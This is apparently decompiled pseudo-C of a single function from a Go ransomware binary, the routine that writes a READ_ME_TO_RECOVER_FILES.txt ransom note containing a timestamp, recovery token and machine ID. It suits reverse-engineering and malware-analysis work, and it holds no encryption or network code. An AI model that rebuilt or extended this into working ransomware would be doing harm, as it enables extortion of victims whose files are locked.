
/* WARNING: Unknown calling convention */
/* Name: main.(*EncryptionEngine).placeRansomNote
   Start: 004db9a0
   End: 004dbb60 */

void main___EncryptionEngine__placeRansomNote
               (main_EncryptionEngine *param_1,undefined8 param_2,undefined8 param_3)

{
  undefined8 extraout_RAX;
  undefined8 extraout_RAX_00;
  undefined8 extraout_RAX_01;
  undefined8 extraout_RAX_02;
  undefined8 extraout_RAX_03;
  int extraout_RCX;
  time_Location *extraout_RCX_00;
  undefined8 extraout_RCX_01;
  undefined8 extraout_RBX;
  undefined8 extraout_RBX_00;
  undefined8 extraout_RBX_02;
  undefined8 extraout_RBX_03;
  int unaff_R14;
  time_Time tVar1;
  main_EncryptionEngine *pmStack0000000000000008;
  undefined8 uStack0000000000000010;
  undefined8 local_58;
  undefined8 uStack_50;
  char *local_48;
  undefined8 uStack_40;
  runtime__type *local_38 [2];
  runtime__type *local_28 [2];
  runtime__type *local_18;
  undefined8 extraout_RBX_01;
  
  pmStack0000000000000008 = param_1;
  uStack0000000000000010 = param_2;
                    /* /root/victims/ransom/daf/enc.go:560 */
  while (local_28 <= *(runtime__type ***)(unaff_R14 + 0x10)) {
                    /* /root/victims/ransom/daf/enc.go:560 */
    runtime_morestack_noctxt();
  }
                    /* /root/victims/ransom/daf/enc.go:564 */
                    /* /root/victims/ransom/daf/enc.go:561 */
  uStack_40 = 0x1c;
  local_48 = "READ_ME_TO_RECOVER_FILES.txt";
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/path/filepath/path.go#L131}
                        */
  local_58 = uStack0000000000000010;
  uStack_50 = param_3;
  path_filepath_join(&local_58,2,2);
                    /* /root/victims/ransom/daf/enc.go:564 */
  os_Stat(extraout_RAX,extraout_RBX);
  if (extraout_RCX != 0) {
                    /* /root/victims/ransom/daf/enc.go:630 */
    time_Now();
    tVar1.ext = extraout_RBX_00;
    tVar1.wall = extraout_RAX_00;
    tVar1.loc = extraout_RCX_00;
    time_Time_Format(tVar1,"2006-01-02 15:04:05",0x13);
                    /* /root/victims/ransom/daf/enc.go:568 */
                    /* /root/victims/ransom/daf/enc.go:630 */
    runtime_convTstring((pmStack0000000000000008->keyManager->recoveryToken).__data,
                        (pmStack0000000000000008->keyManager->recoveryToken).__length);
    local_38[0] = &datatype_String_string;
    runtime_convTstring((pmStack0000000000000008->keyManager->machineID).__data,
                        (pmStack0000000000000008->keyManager->machineID).__length);
    local_28[0] = &datatype_String_string;
    runtime_convTstring(extraout_RAX_01,extraout_RBX_01);
    local_18 = &datatype_String_string;
                    /* /root/victims/ransom/daf/enc.go:568 */
    fmt_Sprintf(&DAT_00539d63,0x929,local_38,3,3);
                    /* /root/victims/ransom/daf/enc.go:633 */
    runtime_stringtoslicebyte(0,extraout_RAX_02,extraout_RBX_02);
    os_WriteFile(extraout_RAX,extraout_RBX,extraout_RAX_03,extraout_RBX_03,extraout_RCX_01,0x124);
                    /* /root/victims/ransom/daf/enc.go:634 */
    return;
  }
                    /* /root/victims/ransom/daf/enc.go:565 */
  return;
}

